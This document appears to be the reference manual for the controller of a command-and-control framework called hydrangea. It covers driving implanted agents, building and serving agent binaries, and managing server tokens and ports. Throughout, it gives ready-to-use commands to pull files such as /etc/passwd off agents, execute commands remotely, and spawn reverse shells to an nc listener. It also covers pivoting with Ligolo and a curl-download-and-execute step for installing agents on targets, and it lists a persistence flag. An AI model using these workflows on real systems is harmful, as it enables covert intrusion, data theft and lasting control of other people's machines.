# Controller — REPL Reference

The controller (`hydrangea-ctl`) is an interactive REPL used to operate the server and issue orders to connected agents. Each command opens a short-lived admin TCP connection, sends one request, reads one reply, and closes. There is no persistent channel.

## Starting the Controller

```bash
poetry run hydrangea-ctl --host <server-ip> --port <admin-port> --auth-token <ctl-secret>

# With TLS + cert pinning
poetry run hydrangea-ctl --host <server-ip> --port <admin-port> --auth-token <ctl-secret> \
  --tls --tls-fingerprint <hex>

# A fingerprint alone implies --tls
poetry run hydrangea-ctl --port <admin-port> --auth-token <ctl-secret> \
  --tls-fingerprint <hex>
```

The controller validates connectivity and the token before entering the REPL. On failure it exits immediately with an error.

## REPL Navigation

| Key | Action |
|---|---|
| **↑ / ↓** | Browse command history (persisted in `~/.hydrangea_history`) |
| **Tab** | Complete command names, agent IDs after `use`/`unuse`, and agent IDs after `--client` |
| **Ctrl+R** | Reverse history search |
| **exit / quit / Ctrl+D** | Prompts for confirmation, then exits |

---

## Context

### `use`

Set the active agent context. Once set, all subsequent commands that accept `--client` will target this agent automatically without needing the flag.

```
hydrangea ❯  use laptop1
hydrangea [laptop1] ❯  session        # targets laptop1 implicitly
```

**Arguments**

| Argument | Description |
|---|---|
| `client` | Agent ID to activate |

---

### `unuse`

Clear the active agent context. If an optional ID is given, only clears when it matches the current context.

```
hydrangea ❯  unuse
hydrangea ❯  unuse laptop1    # only clears if laptop1 is currently active
```

---

## Fleet

### `clients`

List all currently connected agents. Displays each agent's ID, server port, user, hostname, and beacon address.

```
hydrangea ❯  clients
```

The agent list shown here is also used to populate Tab completion for `use`, `unuse`, and `--client`.

---

### `ping`

Send a PING to an agent and display the round-trip time in milliseconds.

```
hydrangea ❯  ping --client laptop1
hydrangea ❯  ping                      # uses active context
hydrangea ❯  ping --timeout 2
```

**Arguments**

| Flag | Default | Description |
|---|---|---|
| `--client` | active context | Target agent ID |
| `--timeout` | `5` | Seconds to wait before giving up |

---

### `session`

Fetch session metadata from an agent: platform, OS, Go version, architecture, PID, username, hostname, cwd, root base, and executable path.

```
hydrangea ❯  session --client laptop1
hydrangea ❯  session
```

**Arguments**

| Flag | Default | Description |
|---|---|---|
| `--client` | active context | Target agent ID |
| `--timeout` | `10` | Seconds to wait for response |

---

## Files

### `list` / `ls`

List a directory on the agent. Results are rendered in a table by default. `ls` is an alias for `list`.

```
hydrangea ❯  list --path /etc
hydrangea ❯  ls --path C:\Users
hydrangea ❯  list --path /tmp --no-wait
hydrangea ❯  list --path /var/log --timeout 30
```

**Arguments**

| Flag | Default | Description |
|---|---|---|
| `--client` | active context | Target agent ID |
| `--path` | `.` | Directory path on the agent |
| `--timeout` | `10` | Seconds to wait for the result |
| `--no-wait` | off | Queue the order and return immediately; result is logged server-side only |

---

### `pull`

Pull a file from the agent to the server's storage. The transfer is always queued — the file appears on the server once the agent processes the order.

```
hydrangea ❯  pull --src /etc/passwd --dest passwd.copy
hydrangea ❯  pull --src C:\Users\user\secret.txt --dest /tmp/secret.txt
```

**Arguments**

| Flag | Required | Description |
|---|---|---|
| `--client` | no | Target agent ID (or active context) |
| `--src` | yes | File path on the agent |
| `--dest` | yes | Save path on the server. Relative paths land in `server_storage/<client_id>/`; absolute paths are written verbatim. |

---

### `push`

Push a local file from the controller machine to an agent.

```
hydrangea ❯  push --src ./script.sh --dest /tmp/script.sh
hydrangea ❯  push --src ./tool.exe --dest C:\Windows\Temp\tool.exe
```

**Arguments**

| Flag | Required | Description |
|---|---|---|
| `--client` | no | Target agent ID (or active context) |
| `--src` | yes | Local file path (on the controller machine) |
| `--dest` | yes | Destination path on the agent |

---

## Execution

### `exec`

Execute a command on an agent and wait for the result. Returns `rc`, `stdout`, and `stderr`.

```
hydrangea ❯  exec --command "uname -a" --shell
hydrangea ❯  exec --command '["cat", "/etc/hostname"]'
hydrangea ❯  exec --command "ipconfig /all" --shell --client win-box
hydrangea ❯  exec --command "long_script.sh" --shell --timeout 120 --cwd /opt
```

**Arguments**

| Flag | Default | Description |
|---|---|---|
| `--client` | active context | Target agent ID |
| `--command` | *(required)* | Command string or JSON array (e.g. `'["ls","-la"]'`) |
| `--shell` | off | Run via platform shell (`cmd.exe /C` on Windows, `/bin/sh -lc` on Unix) |
| `--cwd` | — | Working directory on the agent |
| `--timeout` | `30` | Seconds to wait before timing out |

`rc = -1` means the process timed out or failed to start.

---

### `server-exec`

Run a shell command directly on the machine running the server. Returns `rc`, `stdout`, and `stderr` in the same format as `exec`.

```
hydrangea ❯  server-exec --command "whoami"
hydrangea ❯  server-exec --command "ls /opt/hydrangea" --timeout 10
```

**Arguments**

| Flag | Default | Description |
|---|---|---|
| `--command` | *(required)* | Shell command to run on the server host |
| `--timeout` | `30` | Seconds to wait |

---

### `local`

Run a shell command on the controller machine (5-minute timeout). Useful for starting listeners or checking local state without leaving the REPL.

```
hydrangea ❯  local ls -la ./dist
hydrangea ❯  local nc -lvnp 4444
hydrangea ❯  local openssl x509 -in hydrangea.crt -noout -fingerprint -sha256
```

---

## Advanced

### `reverse-shell`

Tell an agent to dial back to a listener and spawn a shell. The C2 connection stays alive — the shell runs in a background goroutine on the agent.

> **Start your listener before issuing this command.** The agent dials immediately on receiving the order.

```
hydrangea ❯  reverse-shell 192.168.1.10:4444 --client laptop1
hydrangea ❯  reverse-shell 192.168.1.10:4444    # uses active context
```

Use `nc -lvnp 4444` or any standard reverse shell listener.

**Arguments**

| Argument | Description |
|---|---|
| `controller_addr` | Listener address as `host:port` |
| `--client` | Target agent ID (or active context) |

---

### `port-forward`

Upload a Ligolo agent binary to a target and launch it. Internally, this performs a `push` to copy the binary to the agent's root, then sends a `PORT_FORWARD` order with the provided connect arguments.

```
hydrangea ❯  port-forward \
  --ligolo-path ./ligolo-ng_agent_linux_amd64 \
  --connect-args "10.0.0.5:11601 -selfcert" \
  --client laptop1
```

**Arguments**

| Flag | Required | Description |
|---|---|---|
| `--ligolo-path` | yes | Path to the Ligolo agent binary on the controller machine |
| `--connect-args` | yes | Arguments appended after `--connect` when launching the Ligolo agent |
| `--client` | no | Target agent ID (or active context) |

---

## Build & Serve

### `build-client`

Compile Go agents with server parameters and TLS configuration embedded at build time.

```
# Basic build (Linux and Windows amd64)
hydrangea ❯  build-client \
  --server-host 10.0.0.1 --server-port 9001 \
  --build-auth-token beacon-secret

# TLS-pinned agents
hydrangea ❯  build-client \
  --server-host 10.0.0.1 --server-port 9001 \
  --build-auth-token beacon-secret \
  --build-tls --build-tls-fingerprint AA:BB:CC:... \
  --os linux --os windows

# ARM64 Linux only
hydrangea ❯  build-client \
  --server-host 10.0.0.1 --server-port 9001 \
  --build-auth-token beacon-secret \
  --os linux --arch arm64 --out ./dist/arm
```

**Arguments**

| Flag | Default | Description |
|---|---|---|
| `--server-host` | controller `--host` | Server IP/hostname embedded in the agent |
| `--server-port` | controller `--port` | Server agent port embedded in the agent |
| `--build-auth-token` | controller `--auth-token` | Agent token embedded in the binary |
| `--client-id` | — | Agent ID (defaults to hostname at runtime if omitted) |
| `--out` | `./dist` | Output directory |
| `--os` | both | Target OS — `linux` or `windows` (repeatable) |
| `--arch` | `amd64` | Target architecture — `amd64` or `arm64` |
| `--build-tls` | off | Bake `DefaultTLSEnabled=true` into the binary |
| `--build-tls-fingerprint` | — | Bake TLS fingerprint; implies `--build-tls` |
| `--agent-path` | `./client/go` | Path to a custom Go agent source tree |

Output files are named `hydrangea-client-<os>-<arch>[.exe]` and placed in `--out`.

---

### `serve-files`

Start a lightweight HTTP file server to make build artifacts available for retrieval on a target. When bound to `0.0.0.0`, all non-loopback interface URLs are printed.

```
hydrangea ❯  serve-files --path ./dist
✓ File server started  (serving /home/op/hydrangea/dist)
  http://10.0.0.1:8888/
  http://192.168.1.42:8888/

# On target
curl http://10.0.0.1:8888/hydrangea-client-linux-amd64 -o /tmp/agent
chmod +x /tmp/agent && /tmp/agent
```

**Arguments**

| Flag | Default | Description |
|---|---|---|
| `--path` | *(required)* | Directory to serve |
| `--port` | `8888` | Port to listen on |
| `--interface` | `0.0.0.0` | Interface to bind to |

---

### `stop-serve`

Stop the running HTTP file server.

```
hydrangea ❯  stop-serve
```

---

## Server Management

### `server-status`

Show server health and the last 10 log entries from the server's in-memory buffer.

```
hydrangea ❯  server-status
```

Returns: status (`running`), connected agent count, recent log tail.

---

### `server-config`

Show the current server configuration: admin port, agent ports (marked `(startup)` for ports that cannot be removed, `(exclusive)` for ports with bound token sets), global token set (masked), and per-port token bindings.

```
hydrangea ❯  server-config
```

---

### `add-agent-token`

Register a new agent auth token on the server at runtime. Without `--port`, the token is added to the global set and accepted on all agent ports that are not in exclusive mode. With `--port`, the token is added to that port's exclusive set — placing the port in exclusive mode if it wasn't already.

```
hydrangea ❯  add-agent-token --token team-red
hydrangea ❯  add-agent-token --token team-red --port 9002
```

**Arguments**

| Flag | Required | Description |
|---|---|---|
| `--token` | yes | Token to register |
| `--port` | no | Bind exclusively to this agent port |

---

### `add-agent-port`

Open a new agent listening port on the server at runtime without restarting.

```
hydrangea ❯  add-agent-port --port 9003
hydrangea ❯  add-agent-port --port 9003 --token team-blue
```

**Arguments**

| Flag | Required | Description |
|---|---|---|
| `--port` | yes | Port number to open |
| `--token` | no | Bind a token exclusively to this port from the start |

---

### `remove-agent-token`

Remove an agent token from the global set or from a specific port's exclusive set. When the last token is removed from a port's exclusive set, that port reverts to accepting the global token set.

```
hydrangea ❯  remove-agent-token --token team-red
hydrangea ❯  remove-agent-token --token team-red --port 9002
```

**Arguments**

| Flag | Required | Description |
|---|---|---|
| `--token` | yes | Token to remove |
| `--port` | no | Remove from port-exclusive set instead of global |

---

### `remove-agent-port`

Close an agent listening port and evict all agents currently connected on it. The admin port and all startup ports (those specified with `--ports` at server launch) cannot be removed.

```
hydrangea ❯  remove-agent-port --port 9003
```

**Arguments**

| Flag | Required | Description |
|---|---|---|
| `--port` | yes | Agent port to close |

---

### Token Scoping

By default, all `--agent-token` values form a global set accepted on every agent port. When you bind a token to a port with `add-agent-token --port`, that port enters **exclusive mode** — only tokens explicitly bound to it are accepted, and the global set is ignored for that port.

```
# Add a global token
hydrangea ❯  add-agent-token --token shared-token

# Make port 9002 exclusive to one team
hydrangea ❯  add-agent-token --token team-red --port 9002

# Add a new port already in exclusive mode
hydrangea ❯  add-agent-port --port 9003 --token team-blue

# Review the resulting configuration
hydrangea ❯  server-config
```

---

## Help

### `help`

Show the command reference table, or detailed help for a specific command.

```
hydrangea ❯  help
hydrangea ❯  help exec
hydrangea ❯  help build-client
```

---

## Agent CLI Reference

Once a binary is built, these flags are available at runtime to override baked-in defaults:

```
Usage of ./hydrangea-client-linux-amd64:
  -auth-token string         Auth token (default: embedded value)
  -client-id string          Client ID (default: hostname)
  -debug                     Print embedded configuration and exit
  -device-info               Print detailed host information and exit
  -persist                   Install persistence and exit
  -port int                  Server agent port (default: embedded value)
  -root string               Base directory for relative paths (default ".")
  -server string             Server IP/hostname (default: embedded value)
  -test-connection           Test connectivity to server and exit
  -tls                       Connect using TLS
  -tls-fingerprint string    Expected SHA-256 of server cert (hex, colons optional); implies -tls
```
